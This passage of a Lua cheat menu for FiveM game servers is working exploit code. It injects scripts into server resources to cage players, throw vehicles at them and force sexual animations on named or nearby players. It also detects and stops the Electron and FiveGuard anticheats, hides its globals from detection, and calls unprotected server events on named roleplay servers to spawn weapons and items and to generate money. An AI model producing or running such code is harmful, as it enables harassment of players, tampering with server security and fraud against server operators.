        FreezeEntityPosition(obj7, true)
        
        local obj8 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x + 1.05, coords.y - 1.05, coords.z + 1.5, true, true, true)
        SetEntityHeading(obj8, 90.0)
        FreezeEntityPosition(obj8, true)
    end
end

-- MachoMenu Button and Input Box
local CageTargetIdInputBoxHandle = MachoMenuInputbox(PlayerSection, "Cage Target Player ID", "E.g. 123")

MachoMenuButton(PlayerSection, "Cage Player", function()
    local targetId = tonumber(MachoMenuGetInputbox(CageTargetIdInputBoxHandle))
    if targetId and targetId > 0 then
        MachoInjectResource('monitor', string.format([[
            local targetClientId = GetPlayerFromServerId(%d)
            if targetClientId == -1 then
                TriggerEvent('chat:addMessage', { args = { '^1Cage:', 'Player not found! ID: %d' } })
                return
            end
            local ped = GetPlayerPed(targetClientId)
            if not ped or ped <= 0 then
                TriggerEvent('chat:addMessage', { args = { '^1Cage:', 'Invalid player ped! ID: %d' } })
                return
            end
            local coords = GetEntityCoords(ped)
            if not coords then
                TriggerEvent('chat:addMessage', { args = { '^1Cage:', 'Could not get coordinates! ID: %d' } })
                return
            end
            local inveh = IsPedInAnyVehicle(ped)
            if inveh then
                local obj = CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 6.8, coords.y + 1, coords.z - 1.5, false, true, true)
                SetEntityHeading(obj, 90.0)
                CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 0.6, coords.y + 6.8, coords.z - 1.5, false, true, true)
                CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 0.6, coords.y - 4.8, coords.z - 1.5, false, true, true)
                local obj2 = CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x + 4.8, coords.y + 1, coords.z - 1.5, false, true, true)
                SetEntityHeading(obj2, 90.0)
                obj = CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 6.8, coords.y + 1, coords.z + 1.3, false, true, true)
                SetEntityHeading(obj, 90.0)
                CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 0.6, coords.y + 6.8, coords.z + 1.3, false, true, true)
                CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x - 0.6, coords.y - 4.8, coords.z + 1.3, false, true, true)
                obj2 = CreateObject(GetHashKey("prop_const_fence03b_cr"), coords.x + 4.8, coords.y + 1, coords.z + 1.3, false, true, true)
                SetEntityHeading(obj2, 90.0)
            else
                local obj = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.6, coords.y - 1, coords.z - 1, true, true, true)
                FreezeEntityPosition(obj, true)
                local obj2 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.55, coords.y - 1.05, coords.z - 1, true, true, true)
                SetEntityHeading(obj2, 90.0)
                FreezeEntityPosition(obj2, true)
                local obj3 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.6, coords.y + 0.6, coords.z - 1, true, true, true)
                FreezeEntityPosition(obj3, true)
                local obj4 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x + 1.05, coords.y - 1.05, coords.z - 1, true, true, true)
                SetEntityHeading(obj4, 90.0)
                FreezeEntityPosition(obj4, true)
                local obj5 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.6, coords.y - 1, coords.z + 1.5, true, true, true)
                FreezeEntityPosition(obj5, true)
                local obj6 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.55, coords.y - 1.05, coords.z + 1.5, true, true, true)
                SetEntityHeading(obj6, 90.0)
                FreezeEntityPosition(obj6, true)
                local obj7 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x - 0.6, coords.y + 0.6, coords.z + 1.5, true, true, true)
                FreezeEntityPosition(obj7, true)
                local obj8 = CreateObject(GetHashKey("prop_fnclink_03gate5"), coords.x + 1.05, coords.y - 1.05, coords.z + 1.5, true, true, true)
                SetEntityHeading(obj8, 90.0)
                FreezeEntityPosition(obj8, true)
            end
            TriggerEvent('chat:addMessage', { args = { '^2Cage:', 'Cage created! Player ID: %d' } })
        ]], targetId, targetId, targetId, targetId, targetId))
        MachoMenuNotification("Cage", "Cage created! Player ID: " .. targetId)
    else
        MachoMenuNotification("Error", "Please enter a valid player ID!")
    end
end)

-- Blackhole and Drafter spawn script: Spawn vehicle and launch or single drafter spawn
local isBlackholeActive = false
local targetPed = nil
local vehicles = {}

-- Random vehicle model selection (for blackhole)
local vehicleModels = {
    "adder", "comet2", "elegy2", "banshee", "sultan"
}

local function GetRandomVehicleModel()
    return vehicleModels[math.random(1, #vehicleModels)]
end

-- Start blackhole: Spawn 5 vehicles and launch
local function StartBlackhole(targetPlayerId)
    isBlackholeActive = true
    targetPed = GetPlayerPed(GetPlayerFromServerId(targetPlayerId))
    if not targetPed or not DoesEntityExist(targetPed) then
        MachoMenuNotification("Error", "Player ID " .. targetPlayerId .. " not found!")
        isBlackholeActive = false
        return
    end

    local targetCoords = GetEntityCoords(targetPed)
    vehicles = {}

    -- Spawn 5 vehicles (limit for anticheat)
    for i = 1, 5 do
        local model = GetRandomVehicleModel()
        local modelHash = GetHashKey(model)
        RequestModel(modelHash)
        while not HasModelLoaded(modelHash) do
            Citizen.Wait(0)
        end

        local offsetX = math.random(-5, 5)
        local offsetY = math.random(-5, 5)
        local vehicle = CreateVehicle(modelHash, targetCoords.x + offsetX, targetCoords.y + offsetY, targetCoords.z, 0.0, true, true)
        if DoesEntityExist(vehicle) then
            NetworkRegisterEntityAsNetworked(vehicle)
            local netId = NetworkGetNetworkIdFromEntity(vehicle)
            SetNetworkIdCanMigrate(netId, true)
            SetNetworkIdExistsOnAllMachines(netId, true)
            table.insert(vehicles, vehicle)
        end
        SetModelAsNoLongerNeeded(modelHash)
    end

    MachoMenuNotification("Info", "Blackhole started, target ID: " .. targetPlayerId)

    -- Inject blackhole logic to all clients
    MachoInjectResource('monitor', string.format([[
        _G.isBlackholeActive = true
        local targetPed = GetPlayerPed(GetPlayerFromServerId(%d))
        if not targetPed or not DoesEntityExist(targetPed) then
            return
        end

        Citizen.CreateThread(function()
            while _G.isBlackholeActive and DoesEntityExist(targetPed) do
                local targetCoords = GetEntityCoords(targetPed)
                local handle, vehicle = FindFirstVehicle()
                local vehicles = {}
                local success
                repeat
                    if DoesEntityExist(vehicle) then
                        local vehCoords = GetEntityCoords(vehicle)
                        if #(targetCoords - vehCoords) < 50.0 then
                            table.insert(vehicles, vehicle)
                        end
                    end
                    success, vehicle = FindNextVehicle(handle)
                until not success
                EndFindVehicle(handle)

                for _, vehicle in ipairs(vehicles) do
                    if DoesEntityExist(vehicle) then
                        NetworkRegisterEntityAsNetworked(vehicle)
                        local netId = NetworkGetNetworkIdFromEntity(vehicle)
                        SetNetworkIdCanMigrate(netId, true)
                        SetNetworkIdExistsOnAllMachines(netId, true)

                        local vehCoords = GetEntityCoords(vehicle)
                        local direction = (targetCoords - vehCoords)
                        local distance = #(targetCoords - vehCoords)
                        if distance > 2.0 then
                            local speed = 15.0
                            local velocity = direction / distance * speed
                            SetEntityVelocity(vehicle, velocity.x, velocity.y, velocity.z + 5.0)
                        end
                    end
                end

                Citizen.Wait(200)
            end
        end)
    ]], targetPlayerId))
end

-- Stop blackhole
local function StopBlackhole()
    if not isBlackholeActive then
        MachoMenuNotification("Error", "Blackhole is not active!")
        return
    end

    isBlackholeActive = false
    targetPed = nil
    vehicles = {}
    MachoMenuNotification("Info", "Blackhole stopped.")

    -- Inject blackhole stop command to all clients
    MachoInjectResource('monitor', [[
        _G.isBlackholeActive = false
    ]])
end

-- Spawn single drafter vehicle
local function SpawnDrafter(targetPlayerId)
    -- Inject vehicle spawn process to local client
    MachoInjectResource('monitor', string.format([[
        local targetPed = GetPlayerPed(GetPlayerFromServerId(%d))
        if not targetPed or not DoesEntityExist(targetPed) then
            TriggerEvent('chat:addMessage', { args = { '^1Error:', 'Player not found! ID: %d' } })
            return
        end
        local targetCoords = GetEntityCoords(targetPed)
        local model = "drafter"
        local modelHash = GetHashKey(model)
        RequestModel(modelHash)
        while not HasModelLoaded(modelHash) do
            Citizen.Wait(0)
        end
        local offsetX = math.random(-5, 5)
        local offsetY = math.random(-5, 5)
        local vehicle = CreateVehicle(modelHash, targetCoords.x + offsetX, targetCoords.y + offsetY, targetCoords.z, 0.0, true, true)
        if DoesEntityExist(vehicle) then
            NetworkRegisterEntityAsNetworked(vehicle)
            local netId = NetworkGetNetworkIdFromEntity(vehicle)
            SetNetworkIdCanMigrate(netId, true)
            SetNetworkIdExistsOnAllMachines(netId, true)
            TriggerEvent('chat:addMessage', { args = { '^2Info:', 'Drafter vehicle spawned, target ID: %d' } })
        end
        SetModelAsNoLongerNeeded(modelHash)
    ]], targetPlayerId, targetPlayerId, targetPlayerId))

    MachoMenuNotification("Info", "Drafter vehicle spawned, target ID: " .. targetPlayerId)
end

-- MachoMenu Integration
local TargetIdInputBoxHandle = MachoMenuInputbox(PlayerSection, "Target Player ID", "E.g. 123")

MachoMenuButton(PlayerSection, "Start Blackhole", function()
    if isBlackholeActive then
        MachoMenuNotification("Error", "Blackhole is already active! Stop it first.")
        return
    end
    local targetId = tonumber(MachoMenuGetInputbox(TargetIdInputBoxHandle))
    if not targetId or targetId <= 0 then
        MachoMenuNotification("Error", "Please enter a valid player ID!")
        return
    end
    local targetClientId = GetPlayerFromServerId(targetId)
    if targetClientId == -1 then
        MachoMenuNotification("Error", "Player not found! ID: " .. targetId)
        return
    end
    local ped = GetPlayerPed(targetClientId)
    if not ped or ped <= 0 then
        MachoMenuNotification("Error", "Invalid player ped! ID: " .. targetId)
        return
    end
    StartBlackhole(targetId)
end)

MachoMenuButton(PlayerSection, "Stop Blackhole", function()
    StopBlackhole()
end)

MachoMenuButton(PlayerSection, "Spawn Vehicle", function()
    local targetId = tonumber(MachoMenuGetInputbox(TargetIdInputBoxHandle))
    if not targetId or targetId <= 0 then
        MachoMenuNotification("Error", "Please enter a valid player ID!")
        return
    end
    local targetClientId = GetPlayerFromServerId(targetId)
    if targetClientId == -1 then
        MachoMenuNotification("Error", "Player not found! ID: " .. targetId)
        return
    end
    local ped = GetPlayerPed(targetClientId)
    if not ped or ped <= 0 then
        MachoMenuNotification("Error", "Invalid player ped! ID: " .. targetId)
        return
    end
    SpawnDrafter(targetId)
end)

-- Global environment cleanup (for anticheat detection)
local function Cleanup()
    _G["GetRandomVehicleModel"] = nil
    _G["StartBlackhole"] = nil
    _G["StopBlackhole"] = nil
    _G["SpawnDrafter"] = nil
    _G["isBlackholeActive"] = nil
    _G["targetPed"] = nil
    _G["vehicles"] = nil
end

Citizen.CreateThread(function()
    Citizen.Wait(1000) -- Cleanup after script loads
    Cleanup()
end)

MachoMenuText(PlayerSection, "BringV2 Exploit")

-- Text input for EAC ID
local EACIDInputBoxHandle = MachoMenuInputbox(PlayerSection, "Target ID", "E.g. 668")

-- Hug Button
MachoMenuButton(PlayerSection, "Start BringV2", function()
    local eacID = tonumber(MachoMenuGetInputbox(EACIDInputBoxHandle))
    if eacID and eacID > 0 then
        MachoMenuNotification("Hug System", "Hug process started! ID: " .. eacID)
        MachoInjectResource('monitor', string.format([[
            CreateThread(function()
                Wait(1000)

                local targetId = %d

                -- Start carry animation
                TriggerServerEvent('cmg2_animationsCarry:sync', 127, "missfinale_c2mcs_1", "nm", "fin_c2_mcs_1_camman", "firemans_carry", 0.15, 0.27, 0.63, targetId, 100000, 0.0, 49, 33, 1)

                TriggerEvent('chat:addMessage', { args = { '^2Hug System:', 'Trigger sent! ID: %d' } })

                -- Immediately release after animation starts
                Wait(20)  -- You can adjust this time if needed
                TriggerServerEvent("cmg2_animations:stop", targetId)

                -- Release complete, send message to chat
                TriggerEvent('chat:addMessage', { args = { '^2Hug System:', 'Release complete! ID: ' .. targetId } })
            end)
        ]], eacID, eacID))
    else
        MachoMenuNotification("Error", "Please enter a valid EAC ID!")
    end
end)

MachoMenuButton(PlayerSection, "All Bring - Safe", function()
    MachoInjectResource('monitor', [[
        CreateThread(function()
            Wait(1000)

            local myId = PlayerId()
            local players = GetActivePlayers()
            local affected = {}

            for _, pid in ipairs(players) do
                if pid ~= myId then
                    local ped = GetPlayerPed(pid)

                    if DoesEntityExist(ped) then
                        local serverId = GetPlayerServerId(pid)

                        -- Force animation start
                        TriggerServerEvent('cmg2_animations:sync', serverId, "misscarsteal4@director_grip", "grip_idle", "gripidle", 0.5, 0.5, 0.0, serverId, 5000, 0.0, 1, 1, 1)

                        -- Carry animation (fireman carry)
                        Wait(5)
                        TriggerServerEvent('cmg2_animationsCarry:sync', 127, "missfinale_c2mcs_1", "nm", "missfinale_c2mcs_1", "firemans_carry", 0.15, 0.27, 0.63, serverId, 100000, 0.0, 49, 33, 1)

                        table.insert(affected, serverId)
                        Wait(5)
                    end
                end
            end

            print(">> Animations applied, waiting for release...")

            Wait(0)

            for _, targetId in ipairs(affected) do
                TriggerServerEvent("cmg2_animations:stop", targetId)
                Wait(0)
            end
        end)
    ]])

    MachoMenuNotification("Success", "Triggers sent to all players!")
end)

-- Tab: ERP Menu
local ERPTab = MachoMenuAddTab(MenuWindow, "ERP Menu")

-- Group: ERP Operations
local ERPSection = MachoMenuGroup(ERPTab, "ERP Operations", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

-- Text input for ID
local PlayerIDInput = MachoMenuInputbox(ERPSection, "Target Player ID", "E.g. 1")

-- Animation status variable
local isAnimating = false

-- Apply Animation to Specific ID Button
MachoMenuButton(ERPSection, "Apply/Stop Animation to ID", function()
    local targetID = MachoMenuGetInputbox(PlayerIDInput)
    
    if isAnimating then
        MachoInjectResource('monitor', [[
            local playerPed = PlayerPedId()
            ClearPedTasks(playerPed)
            DetachEntity(playerPed, true, true)
            TriggerEvent('chat:addMessage', { args = { '^2ERP System:', 'Animation stopped!' } })
        ]])
        MachoMenuNotification("ERP System", "Animation stopped!")
        isAnimating = false
        return
    end
    
    if targetID and targetID ~= "" then
        MachoInjectResource('monitor', string.format([[
            local targetID = %s
            local targetPed = GetPlayerPed(GetPlayerFromServerId(tonumber(targetID)))
            
            if targetPed and targetPed ~= 0 then
                local playerPed = PlayerPedId()
                local animDict = "rcmpaparazzo_2"
                local animName = "shag_loop_a"
                
                RequestAnimDict(animDict)
                while not HasAnimDictLoaded(animDict) do
                    Citizen.Wait(0)
                end
                
                TaskPlayAnim(playerPed, animDict, animName, 8.0, -8.0, -1, 1, 0, false, false, false)
                AttachEntityToEntity(playerPed, targetPed, 11816, 0.0, -0.6, 0.0, 0.5, 0.5, 0.0, true, true, true, true, 0, true)
                
                TriggerEvent('chat:addMessage', { args = { '^2ERP System:', 'Animation applied to ID ' .. targetID .. '!' } })
            else
                TriggerEvent('chat:addMessage', { args = { '^1ERP System:', 'Invalid or non-existent player ID!' } })
            end
        ]], targetID))
        
        MachoMenuNotification("ERP System", "Animation applied to ID " .. targetID .. "!")
        isAnimating = true
    else
        MachoMenuNotification("Error", "Please enter a valid player ID!")
    end
end)

-- Fuck Nearby Player Button
MachoMenuButton(ERPSection, "Fuck Nearby Player", function()
    if isAnimating then
        MachoInjectResource('monitor', [[
            local playerPed = PlayerPedId()
            ClearPedTasks(playerPed)
            DetachEntity(playerPed, true, true)
            TriggerEvent('chat:addMessage', { args = { '^2ERP System:', 'Animation stopped!' } })
        ]])
        MachoMenuNotification("ERP System", "Animation stopped!")
        isAnimating = false
        return
    end
    
    MachoInjectResource('monitor', [[
        local playerPed = PlayerPedId()
        local playerCoords = GetEntityCoords(playerPed)
        local peds = {}
        local pedHandle, ped = FindFirstPed()
        local success
        
        repeat
            if DoesEntityExist(ped) and ped ~= playerPed then
                local pedCoords = GetEntityCoords(ped)
                if Vdist(playerCoords, pedCoords) < 10.0 then
                    table.insert(peds, ped)
                end
            end
            success, ped = FindNextPed(pedHandle)
        until not success
        EndFindPed(pedHandle)
        
        local closestPed = nil
        local closestDistance = 3.0
        
        for _, ped in pairs(peds) do
            local pedCoords = GetEntityCoords(ped)
            local distance = Vdist(playerCoords, pedCoords)
            if distance < closestDistance and ped ~= playerPed then
                closestPed = ped
                closestDistance = distance
            end
        end
        
        if closestPed then
            local animDict = "rcmpaparazzo_2"
            local animName = "shag_loop_a"
            
            RequestAnimDict(animDict)
            while not HasAnimDictLoaded(animDict) do
                Citizen.Wait(0)
            end
            
            TaskPlayAnim(playerPed, animDict, animName, 8.0, -8.0, -1, 1, 0, false, false, false)
            AttachEntityToEntity(playerPed, closestPed, 11816, 0.0, -0.6, 0.0, 0.5, 0.5, 0.0, true, true, true, true, 0, true)
            
            TriggerEvent('chat:addMessage', { args = { '^2ERP System:', 'Animation applied to nearby ped!' } })
        else
            TriggerEvent('chat:addMessage', { args = { '^1ERP System:', 'No suitable ped nearby!' } })
        end
    ]])
    
    MachoMenuNotification("ERP System", "Animation applied to nearby ped!")
    isAnimating = true
end)

-- Fuck Nearby Exhaust Button
MachoMenuButton(ERPSection, "Fuck Nearby Exhaust", function()
    if isAnimating then
        MachoInjectResource('monitor', [[
            local playerPed = PlayerPedId()
            ClearPedTasks(playerPed)
            DetachEntity(playerPed, true, true)
            local originalCoords = GetEntityCoords(playerPed)
            SetEntityCoords(playerPed, originalCoords.x, originalCoords.y, originalCoords.z, false, false, false, true)
            TriggerEvent('chat:addMessage', { args = { '^2ERP System:', 'Animation stopped and returned to original position!' } })
        ]])
        MachoMenuNotification("ERP System", "Animation stopped and returned to original position!")
        isAnimating = false
        return
    end
    
    MachoInjectResource('monitor', [[
        local playerPed = PlayerPedId()
        local playerCoords = GetEntityCoords(playerPed)
        local maxAttachDistance = 10.0
        local vehicles = {}
        local handle, vehicle = FindFirstVehicle()
        local success
        
        repeat
            success, vehicle = FindNextVehicle(handle)
            if success then
                table.insert(vehicles, vehicle)
            end
        until not success
        EndFindVehicle(handle)
        
        local closestVehicle = nil
        local closestDistance = maxAttachDistance
        
        for _, vehicle in ipairs(vehicles) do
            local vehicleCoords = GetEntityCoords(vehicle)
            local distance = Vdist(playerCoords, vehicleCoords)
            if distance < closestDistance then
                closestVehicle = vehicle
                closestDistance = distance
            end
        end
        
        if closestVehicle then
            local vehicleCoords = GetEntityCoords(closestVehicle)
            local heading = GetEntityHeading(closestVehicle)
            local radians = math.rad(heading)
            local rearOffset = 5.0
            local sideOffset = 2.0
            local xRearOffset = rearOffset * math.cos(radians)
            local yRearOffset = rearOffset * math.sin(radians)
            local xSideOffset = sideOffset * math.sin(radians)
            local ySideOffset = -sideOffset * math.cos(radians)
            local offsetCoords = vehicleCoords + vector3(xRearOffset + xSideOffset, yRearOffset + ySideOffset, 0.0)
            
            SetEntityCoords(playerPed, offsetCoords.x, offsetCoords.y, offsetCoords.z, false, false, false, true)
            SetEntityHeading(playerPed, heading)
            
            local animDict = "rcmpaparazzo_2"
            local animName = "shag_loop_a"
            RequestAnimDict(animDict)
            while not HasAnimDictLoaded(animDict) do
                Citizen.Wait(100)
            end
            TaskPlayAnim(playerPed, animDict, animName, 8.0, -8.0, -1, 1, 0, false, false, false)
            
            AttachEntityToEntity(playerPed, closestVehicle, 0, 0.0, -3.0, 0.6, 0.0, 0.0, heading, true, true, false, true, 7, true)
            
            TriggerEvent('chat:addMessage', { args = { '^2ERP System:', 'Animation applied to vehicle exhaust!' } })
        else
            TriggerEvent('chat:addMessage', { args = { '^1ERP System:', 'No suitable vehicle nearby!' } })
        end
    ]])
    
    MachoMenuNotification("ERP System", "Animation applied to vehicle exhaust!")
    isAnimating = true
end)

-- Anticheat Checker Menu
local AntiCheatTab = MachoMenuAddTab(MenuWindow, "Anticheat Check")

-- Section positioning (small value for UP, e.g., 10)
local SectionStartY = 10
local SectionPadding = 5

-- Anticheat Checker Group
local AntiCheatSection = MachoMenuGroup(AntiCheatTab, "Anticheat Checker", TabSectionWidth, SectionStartY, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

-- Variables to store detected resource names and statuses
local detectedElectronResource = ""
local isElectronStopped = false
local detectedFiveGuardResource = ""
local isFiveGuardStopped = false

-- Electron Anticheat Scan Function
local function ScanElectronAnticheat()
    local foundAnticheat = false
    local foundScriptName = ""

    local resources = GetNumResources()
    for i = 0, resources - 1 do
        local resource = GetResourceByFindIndex(i)
        -- Try to load fxmanifest.lua file
        local manifest = LoadResourceFile(resource, "fxmanifest.lua")
        if manifest then
            -- Look for Electron Anticheat specific text
            if string.find(manifest, "https://electron-services.com") or 
            string.find(manifest, "Electron Services") or 
            string.find(manifest, "The most advanced fiveM anticheat") then
                foundAnticheat = true
                foundScriptName = resource
                detectedElectronResource = resource -- Store detected resource
                break
            end
        end
    end

    return foundAnticheat, foundScriptName
end

-- FiveGuard Anticheat Scan Function
local function ScanFiveGuardAnticheat()
    local foundAnticheat = false
    local foundScriptName = ""

    local resources = GetNumResources()
    for i = 0, resources - 1 do
        local resource = GetResourceByFindIndex(i)
        local files = GetNumResourceMetadata(resource, 'client_script')
        for j = 0, files - 1 do
            local metadata = GetResourceMetadata(resource, 'client_script', j)
            if metadata ~= nil then
                if string.find(metadata, "obfuscated") then
                    foundAnticheat = true
                    foundScriptName = resource
                    detectedFiveGuardResource = resource -- Store detected resource
                    break
                end
            end
        end
        if foundAnticheat then break end
    end

    return foundAnticheat, foundScriptName
end

-- Electron Anticheat Scan Button
MachoMenuButton(AntiCheatSection, "Scan for Electron Anticheat", function()
    CreateThread(function()
        local foundAnticheat, foundScriptName = ScanElectronAnticheat()

        Wait(100)

        if foundAnticheat then
            MachoMenuNotification("[Anticheat Checker]", "Electron Anticheat System Found: " .. foundScriptName .. "")
        else
            MachoMenuNotification("[Anticheat Checker]", "Electron Anticheat Not Found!")
            detectedElectronResource = "" -- Reset if no detection
            isElectronStopped = false
        end
    end)
end)

-- FiveGuard Anticheat Scan Button
MachoMenuButton(AntiCheatSection, "Scan for FiveGuard", function()
    CreateThread(function()
        local foundAnticheat, foundScriptName = ScanFiveGuardAnticheat()

        Wait(100)

        if foundAnticheat then
            MachoMenuNotification("[Anticheat Checker]", "FiveGuard Anticheat System Found: " .. foundScriptName .. "")
        else
            MachoMenuNotification("[Anticheat Checker]", "FiveGuard Anticheat Not Found!")
            detectedFiveGuardResource = "" -- Reset if no detection
            isFiveGuardStopped = false
        end
    end)
end)

-- Electron Anticheat Stop/Start Button
MachoMenuButton(AntiCheatSection, "Stop/Start Electron Anticheat", function()
    CreateThread(function()
        -- First scan
        local foundAnticheat, foundScriptName = ScanElectronAnticheat()

        Wait(100)

        if foundAnticheat then
            if not isElectronStopped then
                -- Stop resource
                MachoResourceStop(detectedElectronResource)
                MachoMenuNotification("[Anticheat Checker]", "Electron Anticheat Stopped: " .. detectedElectronResource .. "")
                isElectronStopped = true
            else
                -- Start resource
                MachoResourceStart(detectedElectronResource)
                MachoMenuNotification("[Anticheat Checker]", "Electron Anticheat Started: " .. detectedElectronResource .. "")
                isElectronStopped = false
            end
        else
            MachoMenuNotification("[Anticheat Checker]", "Electron Anticheat Not Found!")
            detectedElectronResource = ""
            isElectronStopped = false
        end
    end)
end)

-- FiveGuard Anticheat Stop/Start Button
MachoMenuButton(AntiCheatSection, "Stop/Start FiveGuard Anticheat", function()
    CreateThread(function()
        -- First scan
        local foundAnticheat, foundScriptName = ScanFiveGuardAnticheat()

        Wait(100)

        if foundAnticheat then
            if not isFiveGuardStopped then
                -- Stop resource
                MachoResourceStop(detectedFiveGuardResource)
                MachoMenuNotification("[Anticheat Checker]", "FiveGuard Anticheat Stopped: " .. detectedFiveGuardResource .. "")
                isFiveGuardStopped = true
            else
                -- Start resource
                MachoResourceStart(detectedFiveGuardResource)
                MachoMenuNotification("[Anticheat Checker]", "FiveGuard Anticheat Started: " .. detectedFiveGuardResource .. "")
                isFiveGuardStopped = false
            end
        else
            MachoMenuNotification("[Anticheat Checker]", "FiveGuard Anticheat Not Found!")
            detectedFiveGuardResource = ""
            isFiveGuardStopped = false
        end
    end)
end)

TextHandle = MachoMenuText(SecondSection, "SomeText")

MachoMenuButton(SecondSection, "Change Text Example", function()
    MachoMenuSetText(TextHandle, "ChangedText")
end)

Citizen.CreateThread(function()
    -- Get server name and IP address
    local serverName = GetConvar("sv_hostname", "N/A")
    local serverIP = GetConvar("sv_endpoint", "N/A")

    -- If sv_hostname couldn't be retrieved, use GetCurrentServerEndpoint as alternative
    if serverName == "N/A" then
        serverName = GetCurrentServerEndpoint() or "Unknown Server"
    end

    -- Server name check
    if KeysBin == "wex" then
        -- Wex Roleplay tab
        local ThirdTab = MachoMenuAddTab(MenuWindow, "Wex Roleplay")
        ThirdSection = MachoMenuGroup(ThirdTab, "Wex Roleplay", TabSectionWidth, 0, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

        InputBoxHandle = MachoMenuInputbox(ThirdSection, "Item to Spawn", "...")
        MachoMenuButton(ThirdSection, "Spawn Item", function()
            local LocatedText = { item = MachoMenuGetInputbox(InputBoxHandle), amount = 1 }

            -- Check item name and amount
            if LocatedText.item and LocatedText.item ~= "" then
                -- Add item to server (correct format)
                MachoInjectResource('m-Tequila', string.format([[
                    TriggerServerEvent('m-Tequila:server:CraftAlcoholic', "%s", %d)
                ]], LocatedText.item, LocatedText.amount))
            else
                MachoMenuNotification("Error", "Please enter a valid item name!")
            end
        end)

        -- Edge Roleplay server operations
        local ThirdTab = MachoMenuAddTab(MenuWindow, "Edge Roleplay")
        local JobExploitGroup = MachoMenuGroup(ThirdTab, "Item Exploit", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, 300)

        -- Item name input box
        local InputBoxHandle = MachoMenuInputbox(JobExploitGroup, "Item Code", "e.g. weapon_g19")
        -- Amount input box
        local AmountBoxHandle = MachoMenuInputbox(JobExploitGroup, "Amount", "e.g. 1")

        MachoMenuButton(JobExploitGroup, "Give Item", function()
            local job = MachoMenuGetInputbox(InputBoxHandle) -- Item code
            local amount = tonumber(MachoMenuGetInputbox(AmountBoxHandle)) -- Amount (converted to number)

            if job and job ~= "" and amount and amount > 0 then
                -- Give item to server
                MachoInjectResource('monitor', string.format([[
                    TriggerServerEvent('horizon_paymentsystem:giveItem', "%s", %d)
                ]], job, amount))
            else
                MachoMenuNotification("Error", "Please enter a valid Item code and amount!")
            end
        end)

        -- Boz RP Exploit menu integration
        local ExploitTab = MachoMenuAddTab(MenuWindow, "Boz RP Exploit")
        local ExploitSection = MachoMenuGroup(ExploitTab, "Boz RP Money Exploit", TabSectionWidth, 0, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

        -- Exploit status variable
        local exploitRunning = false
        local shouldStop = false

        -- Start/Stop money exploit button
        MachoMenuButton(ExploitSection, "Start/Stop Money Exploit", function()
            exploitRunning = not exploitRunning
            if exploitRunning then
                shouldStop = false
                MachoInjectResource('monitor', [[
                    Citizen.CreateThread(function()
                        while true do
                            if shouldStop then
                                break
                            end
                            TriggerServerEvent('akela_karpuz:process')
                            TriggerServerEvent('akela_karpuz:take')
                            Citizen.Wait(20)
                        end
                    end)
                ]])
            else
                shouldStop = true
                MachoInjectResource('monitor', [[
                    shouldStop = true
                    TriggerEvent('chat:addMessage', { args = { '^2Exploit System:', 'Money exploit stopped!' } })
                ]])
            end
        end)
        -- Quasar Roleplay server operations
        local ItemExploitTab = MachoMenuAddTab(MenuWindow, "Quasar Roleplay")
        ItemExploitSection = MachoMenuGroup(ItemExploitTab, "Quasar Roleplay", TabSectionWidth, 9, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

        -- Item name input box
        ItemInputBoxHandle = MachoMenuInputbox(ItemExploitSection, "Item Name", "...")
        -- Amount input box
        AmountInputBoxHandle = MachoMenuInputbox(ItemExploitSection, "Amount", "1")

        MachoMenuButton(ItemExploitSection, "Add Item", function()
            local ItemData = { 
                item = MachoMenuGetInputbox(ItemInputBoxHandle), 
                amount = tonumber(MachoMenuGetInputbox(AmountInputBoxHandle)) or 1 
            }

            if ItemData.item and ItemData.item ~= "" and ItemData.amount > 0 then
                -- Add item to server
                MachoInjectResource('any', string.format([[
                    TriggerServerEvent('sedat:Server:AddItem', "%s", %d)
                ]], ItemData.item, ItemData.amount, ItemData.item, ItemData.amount))
            else
                MachoMenuNotification("Error", "Please enter a valid item name and amount!")
            end
        end)
        -- Valoria Roleplay server operations
        local RefundMenuTab = MachoMenuAddTab(MenuWindow, "Valoria Roleplay")
        local ValoriaSection = MachoMenuGroup(RefundMenuTab, "Valoria Roleplay", TabSectionWidth, 0, MenuSize.x - TabSectionWidth + 150, MenuSize.y)

        ----------------------------
        -- 1. MONEY REFUND --
        ----------------------------
        MachoMenuText(ValoriaSection, "Money Exploit")
        local PaymentTypeInputBoxHandle = MachoMenuInputbox(ValoriaSection, "Payment Type", "Only write Cash or Bank")
        local RefundAmountInputBoxHandle = MachoMenuInputbox(ValoriaSection, "Money Amount", "e.g. 10000")

        MachoMenuButton(ValoriaSection, "Print Money", function()
            local RefundData = {
                paymentType = MachoMenuGetInputbox(PaymentTypeInputBoxHandle),
                refund = tonumber(MachoMenuGetInputbox(RefundAmountInputBoxHandle)) or 11111,
                playerId = GetPlayerServerId(PlayerId())
            }

            if RefundData.paymentType and RefundData.paymentType ~= "" and RefundData.refund > 0 then
                MachoInjectResource('monitor', string.format([[ 
                    TriggerServerEvent('CL-PoliceGarageV2:RefundRent', "%s", %d, %d, "policejob") 
                ]], RefundData.paymentType, RefundData.refund, RefundData.playerId))
            else
                MachoMenuNotification("Error", "Please enter a valid payment type and amount!")
            end
        end)

        ------------------------
        -- 2. SEND VEHICLE --
        ------------------------
        MachoMenuText(ValoriaSection, "Database Vehicle Exploit")
        local InputBoxVehicleName = MachoMenuInputbox(ValoriaSection, "Vehicle Name", "e.g. sultan")

        MachoMenuButton(ValoriaSection, "Send Vehicle", function()
